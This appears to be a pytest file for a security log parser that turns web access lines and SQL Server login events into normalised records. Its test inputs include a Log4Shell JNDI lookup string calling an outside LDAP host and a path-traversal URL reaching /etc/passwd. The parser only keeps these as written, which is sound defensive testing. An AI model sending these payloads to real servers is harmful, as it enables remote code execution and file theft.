"""Tests for web access lines and SQL Server logins: Phase 13, Block 13.13.

Rules: docs/log-sources.md, "Web access logs and SQL Server logins". The real samples
(tests/samples/NIX_SYSTEM/web_access_real.log, tests/samples/WINEVTLOG/mssql_real.xml) prove whole
events from the lab; these tests check the edges one at a time.
"""

from datetime import UTC, datetime
from xml.sax.saxutils import escape

import pytest

from hunter_killer.ingest import RawLog
from hunter_killer.ingest.eventxml import read_event
from hunter_killer.parsers.nix_system import parse_nix_system
from hunter_killer.parsers.winevtlog import parse_winevtlog
from hunter_killer.udm import (
    Action,
    ApplicationProtocol,
    EventType,
    LogType,
    Mechanism,
    UdmEvent,
    canonical_json,
)

T = datetime(2026, 12, 14, 9, 0, tzinfo=UTC)
HEADER = "<174>1 2026-12-14T08:46:28.042996+00:00 web01 nginx-access - - - "
COMBINED = (
    '198.51.100.7 - - [14/Dec/2026:08:46:28 +0000] "GET /directory/?q=clark HTTP/1.1" 200 174 '
    '"http://intranet.lab.local/" "Mozilla/5.0 (X11; Linux x86_64)"'
)


def _line(text: str) -> UdmEvent:
    raw = RawLog(
        text=text,
        log_type=LogType.NIX_SYSTEM,
        source_file="web.log",
        record_index=1,
        occurrence=1,
        received_at=T,
    )
    [event] = parse_nix_system(raw)
    return event


def _web(message: str, *, header: str = HEADER) -> UdmEvent:
    return _line(header + message)


def _ips(event: UdmEvent) -> list[str]:
    return [str(address) for address in event.principal.ip]


def _actions(event: UdmEvent) -> list[Action]:
    return [action for result in event.security_result for action in result.action]


# --- web access lines ----------------------------------------------------------------------------


def test_a_combined_line_is_a_web_request() -> None:
    event = _web(COMBINED)
    assert event.metadata.event_type is EventType.NETWORK_HTTP
    assert event.metadata.product_event_type == "http_access"
    assert _ips(event) == ["198.51.100.7"]
    # The server answered: the header's host is the target, not the principal.
    assert event.target.hostname == "web01"
    assert event.target.application == "nginx-access"
    assert event.principal.hostname is None
    assert event.target.url == "/directory/?q=clark"
    assert event.network is not None
    assert event.network.application_protocol is ApplicationProtocol.HTTP
    assert event.network.received_bytes == 174
    assert event.network.http is not None
    assert event.network.http.method == "GET"
    assert event.network.http.response_code == 200
    assert event.network.http.referral_url == "http://intranet.lab.local/"
    assert event.network.http.user_agent == "Mozilla/5.0 (X11; Linux x86_64)"
    assert event.additional["http_version"] == "HTTP/1.1"
    assert event.additional["log_time"] == "14/Dec/2026:08:46:28 +0000"


def test_a_common_line_has_no_referrer_or_agent() -> None:
    event = _web('203.0.113.9 - - [14/Dec/2026:08:46:27 +0000] "GET / HTTP/1.1" 200 45')
    assert event.metadata.event_type is EventType.NETWORK_HTTP
    assert event.network is not None
    assert event.network.http is not None
    assert event.network.http.user_agent is None
    assert event.network.http.referral_url is None


def test_dashes_mean_nothing() -> None:
    event = _web('203.0.113.9 - - [14/Dec/2026:08:46:27 +0000] "HEAD / HTTP/1.0" 304 - "-" "-"')
    assert event.network is not None
    assert event.network.received_bytes is None
    assert event.network.http is not None
    assert event.network.http.user_agent is None
    assert event.principal.user is None or event.principal.user.userid is None
    assert "http_ident" not in event.additional


def test_a_basic_auth_user_and_ident_are_kept() -> None:
    event = _web(
        '203.0.113.9 idx tomcat [14/Dec/2026:08:46:27 +0000] "GET /manager/html HTTP/1.1" 200 9'
    )
    assert event.principal.user is not None
    assert event.principal.user.userid == "tomcat"
    assert event.additional["http_ident"] == "idx"


@pytest.mark.parametrize(
    "program", ["nginx-access", "nginx", "httpd", "apache2", "apache-access", "docker-web"]
)
def test_every_web_program_is_read(program: str) -> None:
    header = f"<166>1 2026-12-14T08:46:27.560536+00:00 vuln01 {program} 2569 - -  "
    event = _web(COMBINED, header=header)
    assert event.metadata.event_type is EventType.NETWORK_HTTP
    assert event.target.process is not None
    assert event.target.process.pid == "2569"


def test_another_program_is_not_read() -> None:
    event = _web(COMBINED, header=HEADER.replace("nginx-access", "sshd"))
    assert event.metadata.event_type is EventType.GENERIC_EVENT


@pytest.mark.parametrize("program", ["docker", "docker-"])
def test_docker_without_a_container_name_is_not_a_container(program: str) -> None:
    event = _web(COMBINED, header=HEADER.replace("nginx-access", program))
    assert event.metadata.event_type is EventType.GENERIC_EVENT


def test_an_error_line_stays_generic() -> None:
    event = _web(
        '2026/12/14 08:46:28 [error] 2292#2292: *12 open() "/var/www/x" failed (2: No such file '
        'or directory), client: 127.0.0.1, server: intranet, request: "GET /x HTTP/1.1"'
    )
    assert event.metadata.event_type is EventType.GENERIC_EVENT
    assert event.metadata.product_event_type == "generic"


def test_a_request_that_does_not_split_is_kept_whole() -> None:
    event = _web('203.0.113.9 - - [14/Dec/2026:08:46:27 +0000] "\\x16\\x03\\x01" 400 157 "-" "-"')
    assert event.metadata.event_type is EventType.NETWORK_HTTP
    assert event.additional["http_request"] == "\\x16\\x03\\x01"
    assert event.target.url is None
    assert event.network is not None
    assert event.network.http is not None
    assert event.network.http.method is None
    assert event.network.http.response_code == 400


def test_an_escaped_quote_inside_a_part_is_kept_as_written() -> None:
    event = _web(
        '203.0.113.9 - - [14/Dec/2026:08:46:27 +0000] "GET /a HTTP/1.1" 200 1 "-" '
        '"curl \\"x\\" ${jndi:ldap://203.0.113.66/a}"'
    )
    assert event.network is not None
    assert event.network.http is not None
    assert event.network.http.user_agent == 'curl \\"x\\" ${jndi:ldap://203.0.113.66/a}'


def test_a_path_traversal_url_is_kept_as_written() -> None:
    url = "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd"
    event = _web(f'203.0.113.9 - - [14/Dec/2026:08:46:27 +0000] "GET {url} HTTP/1.1" 403 199')
    assert event.target.url == url


def test_a_mapped_ipv6_client_is_written_as_ipv4() -> None:
    event = _web(COMBINED.replace("198.51.100.7", "::ffff:198.51.100.7"))
    assert _ips(event) == ["198.51.100.7"]


@pytest.mark.parametrize("client", ["intranet.lab.local", "fe80::1%eth0", "999.1.1.1"])
def test_a_client_that_is_not_an_address_goes_to_additional(client: str) -> None:
    event = _web(COMBINED.replace("198.51.100.7", client))
    assert event.metadata.event_type is EventType.NETWORK_HTTP
    assert _ips(event) == []
    assert event.additional["http_client"] == client


def test_a_size_too_big_for_udm_is_kept_in_additional() -> None:
    event = _web(COMBINED.replace(" 200 174 ", " 200 9999999999999999999 "))
    assert event.metadata.event_type is EventType.NETWORK_HTTP
    assert event.network is not None
    assert event.network.received_bytes is None
    assert event.additional["http_bytes"] == "9999999999999999999"


@pytest.mark.parametrize(
    "message",
    [
        COMBINED + " extra",  # a custom format: more fields than Combined
        COMBINED.replace(" 200 ", " 2000 "),  # a status is 3 digits
        COMBINED.replace("[14/Dec", "14/Dec"),  # no time in brackets
        COMBINED.replace(' "Mozilla/5.0 (X11; Linux x86_64)"', ""),  # a referrer, no agent
    ],
)
def test_a_line_that_does_not_fit_stays_generic(message: str) -> None:
    event = _web(message)
    assert event.metadata.event_type is EventType.GENERIC_EVENT


def test_a_long_hostile_line_does_not_hang() -> None:
    # A quoted part with many backslashes and no closing quote: no backtracking blow-up.
    message = '203.0.113.9 - - [x] "' + "\\" * 50_000 + "a"
    event = _web(message)
    assert event.metadata.event_type is EventType.GENERIC_EVENT


# --- SQL Server logins ---------------------------------------------------------------------------

PROVIDER = "MSSQL$SQLEXPRESS"


def _xml(
    event_id: int,
    data: list[str],
    *,
    provider: str = PROVIDER,
    sid: str | None = None,
    channel: str = "Application",
) -> str:
    security = f"<Security UserID='{sid}'/>" if sid else "<Security/>"
    items = "".join(f"<Data>{escape(item)}</Data>" for item in data)
    return (
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System>"
        f"<Provider Name='{provider}'/><EventID Qualifiers='16384'>{event_id}</EventID>"
        "<Version>0</Version><Level>0</Level><Task>4</Task><Opcode>0</Opcode>"
        "<Keywords>0xa0000000000000</Keywords>"
        "<TimeCreated SystemTime='2026-12-14T08:57:01.9059929Z'/>"
        "<EventRecordID>19571</EventRecordID>"
        f"<Correlation/><Execution ProcessID='0' ThreadID='0'/><Channel>{channel}</Channel>"
        f"<Computer>SQL01.lab.local</Computer>{security}</System>"
        f"<EventData>{items}<Binary>15480000</Binary></EventData></Event>"
    )


def _sql(
    event_id: int,
    data: list[str],
    *,
    provider: str = PROVIDER,
    sid: str | None = None,
    channel: str = "Application",
) -> UdmEvent:
    raw = RawLog(
        # The splitter turns event XML into a flat JSON record (Block 7.8b); the parser reads that.
        text=canonical_json(
            read_event(_xml(event_id, data, provider=provider, sid=sid, channel=channel))
        ),
        log_type=LogType.WINEVTLOG,
        source_file="mssql.xml",
        record_index=1,
        occurrence=1,
        received_at=T,
    )
    [event] = parse_winevtlog(raw)
    return event


def test_a_windows_login_succeeded() -> None:
    sid = "S-1-5-21-1-2-3-1215"
    event = _sql(18453, ["LAB\\WS02$", " [CLIENT: 10.0.3.20]"], sid=sid)
    assert event.metadata.event_type is EventType.USER_LOGIN
    assert _actions(event) == [Action.ALLOW]
    assert event.target.user is not None
    assert event.target.user.userid == "WS02$"
    assert event.target.user.windows_sid == sid
    assert event.target.administrative_domain == "LAB"
    assert event.target.hostname == "SQL01.lab.local"
    assert event.target.application == PROVIDER
    assert _ips(event) == ["10.0.3.20"]
    assert event.principal.hostname is None
    assert event.extensions is not None
    assert event.extensions.auth is not None
    assert event.extensions.auth.mechanism == []
    assert "Data" not in event.additional  # every item was read
    assert "UserID" not in event.additional


def test_a_sql_login_succeeded() -> None:
    event = _sql(18454, ["app_reader", " [CLIENT: 10.0.4.10]"])
    assert _actions(event) == [Action.ALLOW]
    assert event.target.user is not None
    assert event.target.user.userid == "app_reader"
    assert event.target.administrative_domain is None
    assert event.extensions is not None
    assert event.extensions.auth is not None
    assert event.extensions.auth.mechanism == [Mechanism.USERNAME_PASSWORD]


def test_a_login_failed_with_its_reason() -> None:
    event = _sql(
        18456,
        [
            "sa",
            " Reason: Password did not match that for the login provided.",
            " [CLIENT: 10.0.1.20]",
        ],
    )
    assert _actions(event) == [Action.BLOCK]
    assert event.security_result[0].description == (
        "Password did not match that for the login provided."
    )
    assert _ips(event) == ["10.0.1.20"]


def test_the_local_machine_is_not_an_address() -> None:
    event = _sql(18453, ["NT SERVICE\\SQLTELEMETRY$SQLEXPRESS", " [CLIENT: <local machine>]"])
    assert _ips(event) == []
    assert event.additional["sql_client"] == "<local machine>"
    assert event.target.administrative_domain == "NT SERVICE"
    assert "Data" not in event.additional


def test_a_scoped_ipv6_client_keeps_its_zone_apart() -> None:
    event = _sql(18453, ["NT AUTHORITY\\SYSTEM", " [CLIENT: fe80::592b:568e:af95:d3fb%7]"])
    assert _ips(event) == ["fe80::592b:568e:af95:d3fb"]
    assert event.additional["principal_ip_zone"] == "7"


def test_a_mapped_ipv6_sql_client_is_written_as_ipv4() -> None:
    event = _sql(18453, ["LAB\\jdoe", " [CLIENT: ::ffff:10.0.3.20]"])
    assert _ips(event) == ["10.0.3.20"]


def test_an_unknown_item_keeps_the_whole_list() -> None:
    event = _sql(18456, ["sa", " Reason: x", " [CLIENT: 10.0.3.20]", " State: 8"])
    assert event.metadata.event_type is EventType.USER_LOGIN
    assert event.additional["Data"] == ('["sa"," Reason: x"," [CLIENT: 10.0.3.20]"," State: 8"]')


def test_a_login_without_data_is_still_a_login() -> None:
    event = _sql(18456, [])
    assert event.metadata.event_type is EventType.USER_LOGIN
    assert _actions(event) == [Action.BLOCK]
    assert event.target.user is None


@pytest.mark.parametrize("provider", ["MSSQLSERVER", "MSSQL$PROD_01"])
def test_the_default_and_named_instances_are_read(provider: str) -> None:
    event = _sql(18453, ["LAB\\jdoe", " [CLIENT: 10.0.3.20]"], provider=provider)
    assert event.metadata.event_type is EventType.USER_LOGIN
    assert event.target.application == provider


@pytest.mark.parametrize("provider", ["MSSQL", "MSSQL$", "SQLSERVERAGENT", "MSSQL$a b"])
def test_another_provider_stays_generic(provider: str) -> None:
    event = _sql(18453, ["LAB\\jdoe", " [CLIENT: 10.0.3.20]"], provider=provider)
    assert event.metadata.event_type is EventType.GENERIC_EVENT


def test_another_id_stays_generic() -> None:
    event = _sql(17069, ["Microsoft SQL Server 2025 (RTM)"])
    assert event.metadata.event_type is EventType.GENERIC_EVENT
    assert event.principal.hostname == "SQL01.lab.local"


def test_the_same_id_in_another_channel_stays_generic() -> None:
    event = _sql(18456, ["sa", " [CLIENT: 10.0.3.20]"], channel="System")
    assert event.metadata.event_type is EventType.GENERIC_EVENT
